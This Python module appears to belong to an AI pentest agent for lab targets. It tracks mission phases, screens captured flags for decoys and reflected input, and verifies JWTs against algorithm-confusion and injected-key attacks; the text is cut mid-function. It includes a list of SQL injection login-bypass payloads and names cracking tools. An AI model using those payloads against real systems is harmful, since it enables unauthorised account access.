"""P4-C: Validation-first objective tracking and mission budget allocation.

Pure, testable helpers driving four behaviors:

1. **Objective phases** — RECON -> ENUMERATION -> HYPOTHESIS -> VALIDATION ->
   CONFIRMATION -> REPORT. The phase is derived deterministically from
   evidence, potential findings, and confirmed findings.
2. **PotentialFinding** — a structured hypothesis (category, target,
   evidence_refs, confidence, validation_candidates, priority) created from
   evidence. Validation capabilities are limited to the approved capability
   classes listed on the candidate; the AI never invents tool names.
3. **Budget allocation** — explicit configurable shares of ``max_duration``
   per phase; ``remaining_mission_time``, ``tool_time_budget`` and
   ``estimated_next_step_cost`` are exposed to reflection.
4. **Bounded per-tool execution** — one tool may not consume the whole
   mission (``TOOL_MAX_EXECUTION_SECONDS`` cap) and a step whose estimated
   cost does not fit the remaining time (minus the reporting reserve) is
   refused before execution.

No security control is touched here: every validation step still passes the
CommandProposal -> ExecRequest -> exec_gate -> RiskClass -> HITL -> executor
-> audit chain unchanged.
"""
from __future__ import annotations

import hashlib
import hmac
import json
import logging
import os
import re
import secrets
import shlex
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple, Union

logger = logging.getLogger(__name__)

from app.core.config import (
    ESTIMATED_STEP_COST_DEFAULT,
    MISSION_BUDGET_ALLOCATION,
    TOOL_MAX_EXECUTION_SECONDS,
    VALIDATION_CONFIDENCE_THRESHOLD,
)
from app.core import config as _config
from app.nexus.models import (
    EvidenceItem, Finding, MissionState, MissionStep, PotentialFinding,
)

# ── Phases ────────────────────────────────────────────────────────────────────

OBJECTIVE_PHASES: List[str] = [
    "RECON", "ENUMERATION", "HYPOTHESIS", "VALIDATION", "EXPLOITATION",
    "CONFIRMATION", "REPORT",
]

PHASE_RANK: Dict[str, int] = {p: i for i, p in enumerate(OBJECTIVE_PHASES)}

# ── Validation categories -> approved capability class labels ─────────────────

VALIDATION_CLASS_LABELS: Dict[str, str] = {
    "sql_injection": "SQL INJECTION",
    "web_authentication": "AUTHENTICATION",
    "web_authorization": "OBJECT ACCESS",
    "web_file_access": "FILE ACCESS",
    "web_configuration": "WEB CONFIGURATION",
    "version_validation": "VERSION VALIDATION",
    "service_exposure": "SERVICE EXPOSURE",
    # Stage 2 (reasoning study §11/§14): first-class hypothesis classes —
    # previously SSRF evidence could never become a candidate (F-16) and an
    # XSS surface could never reach validation at all.
    "ssrf": "SSRF",
    "xss": "XSS",
}

# category -> tool categories that may be used to validate it (gate-approved
# tools only; the planner is told these labels, never raw tool names).
# Tuples keep the selection order deterministic.
VALIDATION_TOOL_CATEGORIES: Dict[str, tuple] = {
    "sql_injection": ("http_request", "web_vuln"),
    "web_authentication": ("http_request", "http_enumeration", "credential_cracking"),
    # P6b: object-access candidates validate through the sandboxed loopback
    # fetcher only — no new tools, no new execution path.
    "web_authorization": ("http_request",),
    # P6-LFI: file/path-parameter candidates validate through the sandboxed
    # loopback fetcher only — no host-filesystem capability, no new tools.
    "web_file_access": ("http_request",),
    "web_configuration": ("http_request", "http_enumeration", "web_vuln"),
    "version_validation": ("http_fingerprinting", "service_discovery", "web_vuln"),
    "service_exposure": ("service_discovery", "http_fingerprinting"),
    # Stage 2: validated through the sandboxed loopback fetcher only —
    # deterministic percent-encoded probes, no new tools, no gate changes.
    "ssrf": ("http_request",),
    "xss": ("http_request",),
}

# Preferred tool order inside a capability class (sandboxed fetcher first).
_TOOL_ORDER: Dict[str, tuple] = {
    "http_request": ("local_http_fetch", "curl", "wget"),
    "http_enumeration": ("ffuf", "dirsearch", "gobuster", "dirb", "feroxbuster",
                         "wfuzz", "dirbuster", "katana"),
    "web_vuln": ("sqlmap", "nuclei", "nikto", "dalfox", "wpscan"),
    "credential_cracking": ("hydra", "medusa", "ncrack", "john", "hashcat"),
}

_BASE_CONFIDENCE: Dict[str, float] = {
    "sql_injection": 0.55,
    "web_authentication": 0.45,
    "web_authorization": 0.55,
    "web_file_access": 0.50,
    "web_configuration": 0.40,
    "version_validation": 0.35,
    "service_exposure": 0.35,
    "ssrf": 0.55,
    "xss": 0.50,
}

# ── Evidence -> hypothesis heuristics (deterministic, no LLM) ─────────────────

_ENDPOINT_RE = re.compile(
    r"(/?(?:login|admin|hidden|api|register|upload|dashboard|config|backup|"
    r"internal|robots\.txt|secret)[a-zA-Z0-9_./\-]*)"
)
_SQL_RE = re.compile(r"(sql|sqli|inject|database)", re.I)
_VULN_RE = re.compile(
    r"(vulnerab|cve|eol|bypass|weak|exposed|outdated|misconfig|disclosure|default credential)",
    re.I,
)
_SVC_RE = re.compile(
    r"(werkzeug|acmeportal|acmedocs|basehttpserver|simplehttp|httpd|nginx|apache|"
    r"flask|cherrypy|tornado|iis|gunicorn)",
    re.I,
)
# Case-insensitive: evidence facts are stored lowercased (normalize_fact),
# so the same flag token must be recognized in both raw and normalized form.
# The middle segment is a descriptive id and may be multi-character
# ("TGT-AUTH-FLAG-P6-..."), not just the single letters used by the first
# lab targets ("TGT-B-FLAG-...", "TGT-I-FLAG-...").
_FLAG_RE = re.compile(
    r"(TGT-[A-Z0-9_-]+-FLAG-[A-Za-z0-9_-]+|FLAG\{[^}]+\}|RM\{[^}]+\})",
    re.IGNORECASE,
)
_ENUM_HINT_RE = re.compile(r"(/|robots\.txt|login|admin|hidden|api/|endpoint|found:|status: 200)", re.I)

# Raw-tool-output endpoint extraction: action=/href= attributes and absolute
# URLs of the benchmark lab, so endpoint discovery does not depend on the
# LLM observer's wording.
_RAW_ACTION_RE = re.compile(
    r"(?:action|href)\s*=\s*[\"']?(/[a-zA-Z0-9_./\-?&=]+)",
    re.I,
)

AUTH_BYPASS_VARIANTS = (
    "{\"email\":\"' OR true--\",\"password\":\"x\"}",
    "{\"email\":\"admin@juice-sh.op'--\",\"password\":\"x\"}",
    "{\"email\":\"admin'--\",\"password\":\"x\"}",
    "{\"username\":\"admin'--\",\"password\":\"x\"}",
    "{\"username\":\"' OR 1=1--\",\"password\":\"x\"}",
    "username=admin%27--&password=x",
    "email=admin%40test.internal%27--&password=x",
    "username=' OR '1'='1",
    "user=' OR 1=1--&pass=x",
)
_RAW_ABSURL_RE = re.compile(
    # Matches any absolute HTTP/S URL — localhost, IPs, or real hostnames —
    # so endpoint discovery works on unknown targets, not just loopback labs.
    r"(https?://[a-zA-Z0-9._\-]+(:\d{2,5})?/[a-zA-Z0-9_./\-?&=#%@]*)",
    re.I,
)
_JS_ENDPOINT_RE = re.compile(
    r"""["'](/?(?:rest|api|b2b|ftp|v1|v2|auth|admin|users?|products?|orders?|basket|profile|file|search|graphql|rpc|config|assets|public)/[a-zA-Z0-9_./\-?&=]*)["']""",
    re.I,
)
_JS_ROUTE_RE = re.compile(
    r"""\bpath\s*:\s*["']([a-zA-Z0-9_.\-/]+)["']""",
    re.I,
)


def extract_endpoint_facts(output: str, tool: str) -> List[str]:
    """Deterministic endpoint hints from raw tool output (no LLM).

    Returns normalized fact strings like ``endpoint '/login' found in
    local_http_fetch output`` for every distinct path/URL seen in the output.
    These feed the same evidence -> potential-finding pipeline as observer
    facts, so endpoint discovery is reproducible across runs.
    """
    if not output:
        return []
    seen = set()
    facts = []
    _THIRD_PARTY_DOMAINS = {
        "youtube.com", "www.youtube.com", "youtu.be",
        "fonts.googleapis.com", "fonts.gstatic.com",
        "github.com", "raw.githubusercontent.com",
        "w3.org", "www.w3.org",
        "mozilla.org", "developer.mozilla.org",
        "twitter.com", "x.com", "facebook.com", "linkedin.com",
        "schema.org", "gravatar.com", "medium.com", "wikipedia.org",
        "cdnjs.cloudflare.com", "unpkg.com", "jsdelivr.net",
    }
    for m in _RAW_ACTION_RE.finditer(output):
        p = m.group(1)
        if p.startswith("//"):
            continue
        key = p.rstrip("/") or "/"
        if key in seen:
            continue
        seen.add(key)
        facts.append(f"endpoint '{p}' found in {tool} output")
    for m in _RAW_ABSURL_RE.finditer(output):
        u = m.group(1)
        from urllib.parse import urlparse
        try:
            parsed = urlparse(u)
            domain = (parsed.netloc or "").lower().split(":")[0]
            if domain in _THIRD_PARTY_DOMAINS or any(domain.endswith("." + tp) for tp in _THIRD_PARTY_DOMAINS):
                continue
        except Exception:
            pass
        path = u.split("//", 1)[-1]
        path = "/" + path.split("/", 1)[1] if "/" in path else "/"
        key = u.rstrip("/")
        if key in seen:
            continue
        seen.add(key)
        facts.append(f"endpoint '{path}' found in {tool} output")
    for m in _JS_ENDPOINT_RE.finditer(output):
        p = m.group(1).strip()
        if not p.startswith("/"):
            p = "/" + p
        key = p.rstrip("/") or "/"
        if key in seen:
            continue
        seen.add(key)
        facts.append(f"endpoint '{p}' found in {tool} output")
    for m in _JS_ROUTE_RE.finditer(output):
        route = m.group(1).strip()
        if route and route != "**" and route != "":
            p = "/#/" + route.lstrip("/")
            key = p.rstrip("/")
            if key in seen:
                continue
            seen.add(key)
            facts.append(f"endpoint '{p}' found in {tool} output")
    return facts


_DOC_PATTERNS = [
    r"\b(?:example|sample|format|documentation|template|placeholder|dummy|syntax|e\.g\.|such\s+as|tutorial|mock)\b[^.\n]{0,100}",
    r"[^.\n]{0,100}\b(?:example|sample|format|documentation|template|placeholder|dummy|syntax|mock)\b",
]

_REFLECTED_PATTERNS = [
    r"(?:search(?:ed)?\s+for|search\s+term|search\s+results?\s+for|query|echo|user\s+input|reflection|entered)\s*[:=]?\s*['\"]?[^'\"]*",
    r"\b(?:no\s+results?\s+(?:found\s+)?for|results?\s+for)\s*[:=]?\s*['\"]?[^'\"]*",
    r"<input[^>]+value=['\"][^'\"]*",
    r"<textarea[^>]*>[^<]*",
]

_ERROR_PATTERNS = [
    r"\b(?:404\s+not\s+found|cannot\s+get|cannot\s+find|page\s+not\s+found|file\s+not\s+found|resource\s+not\s+found|not\s+found)\b[^.\n]{0,100}",
    r"\b(?:bad\s+request|invalid\s+(?:request|path|url|parameter|token|format)|error\s+404|500\s+internal\s+server\s+error|internal\s+server\s+error|error\s+500)\b[^.\n]{0,100}",
]

_UNRELATED_STATIC_PATHS = (
    "/robots.txt", "/favicon.ico", "/swagger.json", "/swagger/", "/api-docs",
    "/docs", "/license.txt", "/license", "/style.css", "/main.css",
    "/sitemap.xml", "/openapi.json", "/security.txt", "/.well-known/security.txt",
)

_DECOY_FLAG_PATTERNS = [
    r"flag\{(?:decoy|fake|honeypot|trap|canary|test_decoy|not_the_real_flag|dummy_solution)[^}]*\}",
]

_DECOY_CONTEXT_PATTERNS = [
    r"\b(?:decoy\s+challenge|honeypot\s+(?:flag|endpoint|trap)|fake\s+flag|decoy\s+flag|trap\s+flag|canary\s+token|this\s+is\s+not\s+(?:the\s+)?flag)\b",
]

_DECOY_PATHS = (
    "/decoy", "/honeypot", "/fake-flag", "/trap", "/canary", "/test-flag",
)


def is_authentic_flag(
    flag: str,
    output: str = "",
    command: str = "",
    http_status: Optional[int] = None,
    target: str = "",
    state: Optional[MissionState] = None,
    expected_flag: Optional[str] = None,
) -> Tuple[bool, str]:
    """Verify that a candidate flag represents an authentic vulnerability retrieval,
    not reflected input, documentation/sample text, a benign error page, or unrelated content.

    Returns:
        (True, "OK") or (False, reason)
    """
    if not flag:
        return False, "empty flag"

    import urllib.parse
    clean_flag = flag.strip()

    # 1. Reflected input check against command
    if command:
        if clean_flag in command:
            return False, f"flag '{clean_flag}' is reflected from input command"
        quoted_flag = urllib.parse.quote(clean_flag)
        if quoted_flag in command or urllib.parse.quote(clean_flag, safe="") in command:
            return False, f"flag '{clean_flag}' is reflected from input command"

    # 2. Reflected input check against output context
    if output:
        for pat in _REFLECTED_PATTERNS:
            full_pat = pat + re.escape(clean_flag)
            if re.search(full_pat, output, re.IGNORECASE):
                return False, f"flag '{clean_flag}' appears in reflected input context"

    # 3. Quoted documentation / sample / placeholder check
    if clean_flag.lower().startswith(("flag{example", "flag{sample", "flag{dummy", "flag{test", "flag{syntax", "flag{placeholder")):
        return False, f"flag '{clean_flag}' is a placeholder/sample token"

    # 3b. Decoy flag token check
    for dp in _DECOY_FLAG_PATTERNS:
        if re.search(dp, clean_flag, re.IGNORECASE):
            return False, f"flag '{clean_flag}' is a decoy/honeypot token"

    if output:
        for pat in _DOC_PATTERNS:
            if re.search(pat + re.escape(clean_flag), output, re.IGNORECASE) or re.search(re.escape(clean_flag) + pat, output, re.IGNORECASE):
                return False, f"flag '{clean_flag}' appears in quoted documentation or comment"
        html_comment = re.search(r"<!--[\s\S]*?" + re.escape(clean_flag) + r"[\s\S]*?-->", output, re.IGNORECASE)
        if html_comment:
            c_text = html_comment.group(0).lower()
            if any(k in c_text for k in ("example", "sample", "format", "documentation", "placeholder", "dummy", "template")):
                return False, f"flag '{clean_flag}' appears in sample/documentation comment"

        # Decoy challenge content in output
        for dcp in _DECOY_CONTEXT_PATTERNS:
            if re.search(dcp, output, re.IGNORECASE):
                return False, f"flag '{clean_flag}' appears in decoy challenge content"

    # 4. Benign error page check
    effective_status = http_status
    if effective_status is None and output:
        m_st = re.search(r"\bHTTP(?:/\d\.\d)?\s+(\d{3})\b|->\s*HTTP\s+(\d{3})\b", output[:400])
        if m_st:
            try:
                effective_status = int(m_st.group(1) or m_st.group(2))
            except Exception:
                pass

    if effective_status is not None and effective_status in (400, 401, 403, 404, 405, 410, 422, 500, 502, 503):
        return False, f"flag '{clean_flag}' returned with error status HTTP {effective_status}"

    if output:
        for pat in _ERROR_PATTERNS:
            if re.search(pat + re.escape(clean_flag), output, re.IGNORECASE) or re.search(re.escape(clean_flag) + pat, output, re.IGNORECASE):
                return False, f"flag '{clean_flag}' appears in benign error page context"

    # 5. Unrelated response content / challenge location check
    if target:
        t_path = (urllib.parse.urlsplit(target).path or "").lower()
        if any(t_path == p or t_path.startswith(p) for p in _UNRELATED_STATIC_PATHS):
            return False, f"target '{target}' is unrelated documentation or static content, not a challenge location"
        if any(p in t_path for p in _DECOY_PATHS):
            return False, f"target '{target}' is a decoy or honeypot endpoint"

    # 6. Target scope authorization check
    if state is not None and target:
        state_tgt = getattr(state, "target", "") or ""
        if state_tgt:
            t_host = (urllib.parse.urlsplit(target).netloc or target.split("/")[0]).split(":")[0].lower()
            st_host = (urllib.parse.urlsplit(state_tgt).netloc or state_tgt.split("/")[0]).split(":")[0].lower()
            loopbacks = {"127.0.0.1", "localhost", "0.0.0.0", "localhost.localdomain", "::1"}
            is_scope_ok = (t_host == st_host) or (t_host in loopbacks and st_host in loopbacks)
            if not is_scope_ok:
                ts = getattr(state, "target_scope", None)
                if ts is not None:
                    if hasattr(ts, "is_authorized"):
                        is_scope_ok = ts.is_authorized(target)
                    elif hasattr(ts, "contains"):
                        is_scope_ok = ts.contains(t_host)
            if not is_scope_ok:
                return False, f"target '{target}' is not in authorized mission scope"

        # Authorized challenge endpoints check
        ch_endpoints = getattr(state, "challenge_endpoints", None)
        if ch_endpoints and isinstance(ch_endpoints, (list, tuple, set)):
            target_norm = _normalize_target_url(target)
            ch_norms = {_normalize_target_url(ep) for ep in ch_endpoints}
            if target_norm not in ch_norms:
                return False, f"target '{target}' is not in authorized challenge endpoints"

    # 7. Expected challenge flag matching
    exp_flag_val = expected_flag
    if not exp_flag_val and state is not None:
        exp_map = getattr(state, "expected_flags", None)
        if isinstance(exp_map, dict) and target:
            target_norm = _normalize_target_url(target)
            exp_flag_val = exp_map.get(target) or exp_map.get(target_norm)
        if not exp_flag_val:
            exp_flag_val = getattr(state, "expected_flag", None)
    if exp_flag_val and str(exp_flag_val).strip() != clean_flag:
        return False, f"flag '{clean_flag}' does not match expected challenge value '{exp_flag_val}'"

    return True, "authentic retrieved flag"


_AUTH_ERROR_PATTERNS = [
    r"\b(?:invalid (?:credentials?|username|password|email)|login failed|incorrect (?:password|credentials?)|authentication failed|access denied|bad credentials?)\b",
    r"\"error\"\s*:\s*\"[^\"]+\"",
    r"\"success\"\s*:\s*false",
    r"\"status\"\s*:\s*\"(?:error|failed|failure)\"",
    r"\b(?:401\s+unauthorized|403\s+forbidden)\b",
]

_JWT_RE = re.compile(r"(?:\"access_token\"|\"token\"|\"bearerToken\"|\"id_token\")\s*:\s*\"(eyJ[A-Za-z0-9_\-\.]{16,2000})\"", re.I)
_TOKEN_STRING_RE = re.compile(r"(?:\"access_token\"|\"token\"|\"auth_token\"|\"bearerToken\"|\"id_token\")\s*:\s*\"([A-Za-z0-9_\-\.]{16,2000})\"", re.I)
_GENERIC_JWT_RE = re.compile(r"\b(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]*)\b")
_COOKIE_RE = re.compile(r"set-cookie:\s*([A-Za-z0-9_.\-]+=[A-Za-z0-9_.\-%=]{10,})", re.I)
_AUTH_OBJ_RE = re.compile(r"(?:\"user\"|\"profile\"|\"account\")\s*:\s*\{[^{}]*(?:\"id\"|\"email\"|\"role\"|\"username\")[^{}]*\}", re.I)
_AUTH_ENVELOPE_RE = re.compile(r"(?:\"authentication\"|\"auth\")\s*:\s*\{[^{}]*(?:\"token\"|\"jwt\")[^{}]*\}", re.I)

_SUPPORTED_JWT_ALGORITHMS = {
    "HS256", "HS384", "HS512",
    "RS256", "RS384", "RS512",
    "ES256", "ES384", "ES512",
    "PS256", "PS384", "PS512",
}
_SYMMETRIC_ALGORITHMS = {"HS256", "HS384", "HS512"}
_ASYMMETRIC_ALGORITHMS = {
    "RS256", "RS384", "RS512",
    "ES256", "ES384", "ES512",
    "PS256", "PS384", "PS512",
}
_ASYMMETRIC_KEY_MARKERS = (
    "BEGIN PUBLIC KEY",
    "BEGIN RSA PUBLIC KEY",
    "BEGIN CERTIFICATE",
    "BEGIN EC PUBLIC KEY",
    "BEGIN PRIVATE KEY",
    "BEGIN RSA PRIVATE KEY",
    "ssh-rsa",
    "ssh-dss",
    "ecdsa-",
)


def _extract_method(cmd: str = "", default_method: str = "") -> str:
    """Extract HTTP method from command or fallback."""
    if cmd:
        m = re.search(r"(?:-X|-m|--request)\s+([A-Za-z]+)", cmd)
        if m:
            return m.group(1).upper()
    return (default_method or "").upper()


def verify_jwt_token(
    token: str,
    target: str = "",
    state: Optional[MissionState] = None,
    trust_config: Optional[Dict[str, Any]] = None,
    require_valid_signature: Optional[bool] = None,
) -> Tuple[bool, str, Optional[Dict[str, Any]]]:
    """Cryptographically verify a JSON Web Token (JWT).

    Enforces:
    1. Structure: Exactly three dot-separated base64url segments (header, payload, signature).
    2. Encoding: Valid base64url and JSON syntax for header and payload.
    3. Unsigned tokens: Rejects 'alg': 'none', unsupported algorithms, and empty/missing signatures.
    4. Header security & Key ID (kid):
       - Rejects attacker-injected keys (jwk, jku, x5u, x5c).
       - Restricts kid lookup strictly to trusted configuration (prevents traversal / SQLi).
    5. Algorithm pinning & confusion guards:
       - Algorithm must be explicitly allowed by target trust configuration.
       - Symmetric keys cannot be used as asymmetric public keys or vice versa.
       - Algorithm confusion attempts (e.g. public key PEM as HMAC secret) are rejected.
    6. Applicable claims: Valid non-empty claims with identity/subject assertion.
       Validates issuer (iss), audience (aud), expiration (exp), and not-before (nbf).
    7. Fail-closed trust resolution:
       - Failure to resolve trusted key configuration never falls back to decoding-only.
       - Genuine tokens signed with configured algorithm and key remain accepted.

    Returns:
        (True, "valid JWT", payload) or (False, failure_reason, None)
    """
    if not token or not isinstance(token, str):
        return False, "empty or non-string token", None

    clean_tok = token.strip()
    if not clean_tok:
        return False, "empty or whitespace token", None

    parts = clean_tok.split(".")
    if len(parts) != 3:
        return False, f"malformed JWT: token has {len(parts)} dot-separated segments, expected exactly 3", None

    if not parts[0] or not parts[1]:
        return False, "malformed JWT: empty header or payload segment", None

    import base64

    def _b64url_decode(segment: str) -> bytes:
        s = segment.strip()
        rem = len(s) % 4
        if rem > 0:
            s += "=" * (4 - rem)
        return base64.urlsafe_b64decode(s.encode("ascii"))

    # 1. Decode header
    try:
        hdr_bytes = _b64url_decode(parts[0])
        header = json.loads(hdr_bytes.decode("utf-8"))
        if not isinstance(header, dict):
            return False, "malformed JWT: header is not a JSON object", None
    except Exception as ex:
        return False, f"malformed JWT: header decode error ({ex})", None

    # 2. Decode payload
    try:
        pay_bytes = _b64url_decode(parts[1])
        payload = json.loads(pay_bytes.decode("utf-8"))
        if not isinstance(payload, dict):
            return False, "malformed JWT: payload is not a JSON object", None
    except Exception as ex:
        return False, f"malformed JWT: payload decode error ({ex})", None

    # 3. Unsigned token & header parameter checks
    alg = str(header.get("alg", "")).strip()
    if not alg or alg.lower() in ("none", "null", "nil"):
        return False, f"unsigned JWT: algorithm '{alg}' is rejected", None

    alg_upper = alg.upper()
    if alg_upper not in _SUPPORTED_JWT_ALGORITHMS:
        return False, f"unsupported JWT algorithm '{alg}'", None

    if not parts[2].strip():
        return False, "unsigned JWT: missing signature component", None

    try:
        sig_bytes = _b64url_decode(parts[2])
    except Exception as ex:
        return False, f"malformed JWT: signature base64url decode error ({ex})", None

    if len(sig_bytes) == 0:
        return False, "unsigned JWT: empty signature bytes", None

    # Check for untrusted header-injected keys
    for param in ("jwk", "jku", "x5u", "x5c"):
        if param in header:
            allow_hdr = bool(trust_config and trust_config.get("allow_header_keys"))
            if not allow_hdr:
                return False, f"untrusted key parameter in JWT header: '{param}' is rejected (attacker-controlled key parameters not permitted)", None

    # Check kid for path traversal or malicious characters
    kid = header.get("kid")
    kid_str = ""
    if kid is not None:
        kid_str = str(kid)
        if any(c in kid_str for c in ("\x00", "/", "\\")) or ".." in kid_str or len(kid_str) > 256:
            return False, "invalid JWT kid: path traversal or invalid characters detected in key ID", None

    # 4. Applicable base claims validation
    if not payload:
        return False, "invalid JWT claims: payload is empty", None

    valid_id_keys = (
        "sub", "id", "userId", "user_id", "email", "username",
        "role", "identity", "account", "iss", "name", "user"
    )
    has_identity = any(k in payload for k in valid_id_keys)
    if not has_identity and isinstance(payload.get("data"), dict):
        has_identity = any(k in payload["data"] for k in valid_id_keys)
    if not has_identity and isinstance(payload.get("user"), dict):
        has_identity = any(k in payload["user"] for k in valid_id_keys)
    if not has_identity:
        return False, "invalid JWT claims: payload missing identity claims", None

    if "exp" in payload:
        try:
            float(payload["exp"])
        except (ValueError, TypeError):
            return False, "invalid JWT claims: malformed exp claim", None

    if "nbf" in payload:
        try:
            float(payload["nbf"])
        except (ValueError, TypeError):
            return False, "invalid JWT claims: malformed nbf claim", None

    # 5. Resolve authorized target trust configuration
    cfg = dict(trust_config) if trust_config is not None else None
    target_unconfigured = False
    if cfg is None and state is not None:
        target_norm = _normalize_target_url(target)
        host = ""
        if target:
            try:
                import urllib.parse
                host = (urllib.parse.urlsplit(target).netloc or target.split("/")[0]).lower().split(":")[0]
            except Exception:
                pass
        t_configs = getattr(state, "target_trust_config", None)
        if t_configs and isinstance(t_configs, dict):
            if target_norm in t_configs:
                cfg = dict(t_configs[target_norm])
            elif host and host in t_configs:
                cfg = dict(t_configs[host])
            elif target:
                target_unconfigured = True
                cfg = {}
        elif getattr(state, "jwt_secrets", None) and isinstance(state.jwt_secrets, dict):
            secrets_map = state.jwt_secrets
            if target_norm in secrets_map:
                cfg = {"secret": secrets_map[target_norm]}
            elif host and host in secrets_map:
                cfg = {"secret": secrets_map[host]}
            elif target:
                target_unconfigured = True
                cfg = {}
        elif getattr(state, "jwt_secret", None):
            cfg = {"secret": state.jwt_secret}

    if target_unconfigured:
        return False, f"cryptographic verification failed: target '{target}' has no trust configuration in state", None

    if cfg is None:
        cfg = {}

    # 6. Key lookup and kid resolution
    resolved_key = None
    resolved_key_type = None  # "symmetric" or "asymmetric"

    keys_store = cfg.get("keys") or cfg.get("jwks")
    if keys_store:
        if isinstance(keys_store, dict):
            if "keys" in keys_store and isinstance(keys_store["keys"], list):
                if kid_str:
                    for entry in keys_store["keys"]:
                        if isinstance(entry, dict) and str(entry.get("kid", "")) == kid_str:
                            resolved_key = entry
                            break
                    if resolved_key is None:
                        return False, f"cryptographic verification failed: key ID '{kid_str}' not found in target JWKS configuration", None
                elif len(keys_store["keys"]) == 1:
                    resolved_key = keys_store["keys"][0]
                else:
                    return False, "cryptographic verification failed: token missing 'kid' header required for multi-key JWKS", None
            elif kid_str:
                if kid_str in keys_store:
                    resolved_key = keys_store[kid_str]
                else:
                    return False, f"cryptographic verification failed: key ID '{kid_str}' not found in target trust configuration", None
            elif len(keys_store) == 1:
                resolved_key = next(iter(keys_store.values()))
            else:
                return False, "cryptographic verification failed: token missing 'kid' header required for multi-key trust configuration", None
        elif isinstance(keys_store, (list, tuple)):
            if kid_str:
                for entry in keys_store:
                    if isinstance(entry, dict) and str(entry.get("kid", "")) == kid_str:
                        resolved_key = entry
                        break
                if resolved_key is None:
                    return False, f"cryptographic verification failed: key ID '{kid_str}' not found in target trust configuration", None
            elif len(keys_store) == 1:
                resolved_key = keys_store[0]
            else:
                return False, "cryptographic verification failed: token missing 'kid' header required for multi-key trust configuration", None

    if resolved_key is None:
        direct_secret = cfg.get("secret") or cfg.get("key")
        direct_pubkey = cfg.get("public_key") or cfg.get("pubkey")
        cfg_kid = cfg.get("kid")
        if cfg_kid and kid_str and str(cfg_kid) != kid_str:
            return False, f"cryptographic verification failed: key ID '{kid_str}' does not match trusted key ID '{cfg_kid}'", None

        if direct_secret:
            resolved_key = direct_secret
            resolved_key_type = "symmetric"
        elif direct_pubkey:
            resolved_key = direct_pubkey
            resolved_key_type = "asymmetric"

    # Handle JWK dict key conversion
    if isinstance(resolved_key, dict):
        # 1. Check use restriction (RFC 7517 section 4.2)
        key_use = resolved_key.get("use")
        if key_use and str(key_use).lower() != "sig":
            return False, f"cryptographic verification failed: key 'use' parameter '{key_use}' does not permit signature verification (expected 'sig')", None

        # 2. Check key_ops restriction (RFC 7517 section 4.3)
        key_ops = resolved_key.get("key_ops")
        if key_ops is not None:
            ops_set = {str(o).lower() for o in key_ops} if isinstance(key_ops, (list, tuple, set)) else {str(key_ops).lower()}
            if "verify" not in ops_set:
                return False, f"cryptographic verification failed: key_ops parameter {key_ops} does not permit 'verify' operation", None

        # 3. Check key-specific alg restriction (RFC 7517 section 4.4)
        key_alg = resolved_key.get("alg")
        if key_alg and str(key_alg).upper() != alg_upper:
            return False, f"cryptographic verification failed: key-specific algorithm '{key_alg}' does not match requested algorithm '{alg_upper}'", None

        # 4. Check kty vs algorithm family
        kty = str(resolved_key.get("kty", "")).upper()
        if not kty:
            return False, "cryptographic verification failed: malformed JWK key entry (missing 'kty')", None

        if kty == "RSA":
            if alg_upper not in ("RS256", "RS384", "RS512", "PS256", "PS384", "PS512"):
                return False, f"cryptographic verification failed: key type 'RSA' is incompatible with requested algorithm '{alg_upper}'", None
            resolved_key_type = "asymmetric"
            try:
                import jwt as _pyjwt
                pyjwk = _pyjwt.PyJWK.from_dict(resolved_key)
                resolved_key = pyjwk.key
            except Exception as ex:
                return False, f"cryptographic verification failed: malformed RSA JWK key material ({ex})", None

        elif kty == "EC":
            if alg_upper not in ("ES256", "ES384", "ES512"):
                return False, f"cryptographic verification failed: key type 'EC' is incompatible with requested algorithm '{alg_upper}'", None

            # Check EC curve compatibility
            crv = str(resolved_key.get("crv", "")).upper()
            expected_crvs = {
                "ES256": {"P-256", "SECP256R1"},
                "ES384": {"P-384", "SECP384R1"},
                "ES512": {"P-521", "SECP521R1"},
            }
            if crv and crv not in expected_crvs.get(alg_upper, set()):
                return False, f"cryptographic verification failed: EC curve '{crv}' is incompatible with requested algorithm '{alg_upper}'", None

            resolved_key_type = "asymmetric"
            try:
                import jwt as _pyjwt
                pyjwk = _pyjwt.PyJWK.from_dict(resolved_key)
                resolved_key = pyjwk.key
            except Exception as ex:
                return False, f"cryptographic verification failed: malformed EC JWK key material ({ex})", None

        elif kty == "OCT":
            if alg_upper not in _SYMMETRIC_ALGORITHMS:
                return False, f"cryptographic verification failed: key type 'oct' is incompatible with requested algorithm '{alg_upper}'", None
            resolved_key_type = "symmetric"
            k_val = resolved_key.get("k", "")
            if not k_val:
                return False, "cryptographic verification failed: malformed oct JWK key material (missing 'k')", None
            try:
                resolved_key = _b64url_decode(k_val)
            except Exception as ex:
                return False, f"cryptographic verification failed: malformed oct JWK key material ({ex})", None
        else:
            return False, f"cryptographic verification failed: malformed or unsupported JWK key type '{kty}'", None

    # Determine key material characteristics
    is_asym_material = False
    if isinstance(resolved_key, (str, bytes)):
        key_str = resolved_key if isinstance(resolved_key, str) else resolved_key.decode("utf-8", errors="ignore")
        if any(marker in key_str for marker in _ASYMMETRIC_KEY_MARKERS):
            is_asym_material = True
    elif resolved_key is not None and not isinstance(resolved_key, (str, bytes, dict)):
        is_asym_material = True

    if is_asym_material:
        resolved_key_type = "asymmetric"
    elif resolved_key is not None and resolved_key_type is None:
        resolved_key_type = "symmetric"

    # 7. Allowed algorithms policy & algorithm confusion guards
    raw_allowed = cfg.get("allowed_algorithms") or cfg.get("algorithms") or cfg.get("algorithm")
    explicit_allowed = set()
    if raw_allowed:
        if isinstance(raw_allowed, str):
            explicit_allowed = {raw_allowed.strip().upper()}
        elif isinstance(raw_allowed, (list, tuple, set)):
            explicit_allowed = {str(a).strip().upper() for a in raw_allowed if a}

    if explicit_allowed:
        if alg_upper not in explicit_allowed:
            return False, f"cryptographic verification failed: algorithm '{alg_upper}' not allowed by trusted target configuration (allowed: {sorted(explicit_allowed)})", None

    if resolved_key_type == "symmetric":
        if alg_upper not in _SYMMETRIC_ALGORITHMS:
            return False, f"cryptographic verification failed: algorithm confusion detected (token specifies asymmetric algorithm '{alg_upper}' for target configured with symmetric key)", None
        if is_asym_material:
            return False, "cryptographic verification failed: algorithm confusion detected (asymmetric key material cannot be used as symmetric HMAC secret)", None

    if resolved_key_type == "asymmetric":
        if alg_upper not in _ASYMMETRIC_ALGORITHMS:
            return False, f"cryptographic verification failed: algorithm confusion detected (token specifies symmetric algorithm '{alg_upper}' for target configured with asymmetric public key)", None

    # 8. Claims validation against target trust configuration
    # Configurable clock skew / leeway
